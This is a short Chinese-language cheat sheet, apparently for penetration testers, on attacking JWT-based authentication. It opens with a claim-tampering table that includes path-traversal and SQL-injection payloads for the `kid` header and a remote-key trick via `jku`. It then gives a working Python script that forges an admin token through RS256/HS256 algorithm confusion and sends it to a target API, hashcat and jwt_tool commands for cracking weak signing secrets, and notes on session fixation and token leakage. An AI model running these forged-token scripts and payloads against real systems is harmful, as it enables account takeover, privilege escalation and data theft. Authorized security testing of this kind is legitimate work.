# 声明校验清单

逐项改一个声明，观察服务端反应：

| 声明 | 改法 | 说明 |
| --- | --- | --- |
| `alg` | `none` / `HS256` ↔ `RS256` | 算法混淆的核心 |
| `sub` | 换成已知高权用户 | 看是否以令牌为准 |
| `role` / `scope` / `groups` | 提升权限值 | 看后端是否重新查库 |
| `exp` | 改到未来 | 过期校验是否在服务端 |
| `nbf` / `iat` | 改到过去/未来 | 时间窗校验 |
| `aud` | 换成其他服务 | 跨服务重放 |
| `iss` | 换成可信签发方 | 多租户场景 |
| `kid` | `../../etc/passwd`、`' OR 1=1--` | 文件/SQL 注入 |
| `jwk` / `jku` | 指向自建 JWKS | 远程密钥注入 |
| `x5c` | 自签证书链 | 证书链校验缺失 |

## 算法混淆实操

服务端用 RS256 验签、但库接受 `alg` 头时：

```python
import jwt, requests

pub = open("public.pem", "rb").read()
token = jwt.encode({"sub": "admin", "role": "admin"}, pub, algorithm="HS256")
r = requests.get("https://TARGET/api/me", headers={"Authorization": f"Bearer {token}"})
print(r.status_code, r.text)
```

## 弱密钥爆破

```bash
hashcat -m 16500 jwt.txt WORDLIST
# 或用 jwt_tool
python jwt_tool.py TOKEN -C -d WORDLIST
```

命中后重签并请求，200 + 高权数据才算成立。

## 其他

- 会话固定：登录前拿到的 `SESSIONID` 登录后未轮换 → 固定攻击
- 令牌泄漏：URL 参数、Referer、日志、`localStorage` 与 XSS 组合
- 刷新令牌：`refresh_token` 是否绑定客户端、是否可重用
